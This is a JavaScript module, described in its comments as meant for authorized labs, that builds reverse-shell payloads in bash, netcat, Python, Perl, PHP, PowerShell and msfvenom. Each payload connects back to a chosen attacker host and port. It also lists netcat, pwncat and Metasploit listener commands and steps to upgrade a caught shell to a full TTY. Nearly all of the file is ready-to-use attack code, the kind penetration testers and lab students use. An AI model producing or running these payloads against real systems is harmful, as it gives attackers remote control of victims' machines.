// Reverse-shell payload generator for authorized labs. The user runs the listener
// in their own Kali terminal/tmux; these are the payloads to fire on the target.

function generate({ lhost, lport, shell = 'bash' }) {
  const h = lhost;
  const p = lport;
  const payloads = {
    'bash': `bash -i >& /dev/tcp/${h}/${p} 0>&1`,
    'bash-udp': `sh -i >& /dev/udp/${h}/${p} 0>&1`,
    'nc-mkfifo': `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${h} ${p} >/tmp/f`,
    'nc-e': `nc -e /bin/sh ${h} ${p}`,
    'python': `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("${h}",${p}));[os.dup2(s.fileno(),f) for f in(0,1,2)];import pty;pty.spawn("/bin/bash")'`,
    'perl': `perl -e 'use Socket;$i="${h}";$p=${p};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'`,
    'php': `php -r '$s=fsockopen("${h}",${p});exec("/bin/sh -i <&3 >&3 2>&3");'`,
    'powershell': `powershell -nop -c "$c=New-Object System.Net.Sockets.TCPClient('${h}',${p});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sr=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()}"`,
    'msfvenom-linux': `msfvenom -p linux/x64/shell_reverse_tcp LHOST=${h} LPORT=${p} -f elf -o shell.elf`,
    'msfvenom-windows': `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=${h} LPORT=${p} -f exe -o shell.exe`,
  };
  return payloads[shell] ? { [shell]: payloads[shell] } : payloads;
}

// Listener suggestions — run ONE of these on Kali (ideally in tmux) before firing the payload
function listeners({ lport }) {
  return [
    `nc -lvnp ${lport}`,
    `rlwrap nc -lvnp ${lport}`,
    `pwncat-cs -lp ${lport}`,
    `msfconsole -q -x "use multi/handler; set payload linux/x64/shell_reverse_tcp; set LHOST 0.0.0.0; set LPORT ${lport}; run"`,
  ];
}

// After catching a shell, upgrade to a full TTY
const TTY_UPGRADE = [
  `python3 -c 'import pty;pty.spawn("/bin/bash")'`,
  'Ctrl+Z',
  'stty raw -echo; fg',
  'export TERM=xterm',
];

module.exports = { generate, listeners, TTY_UPGRADE };
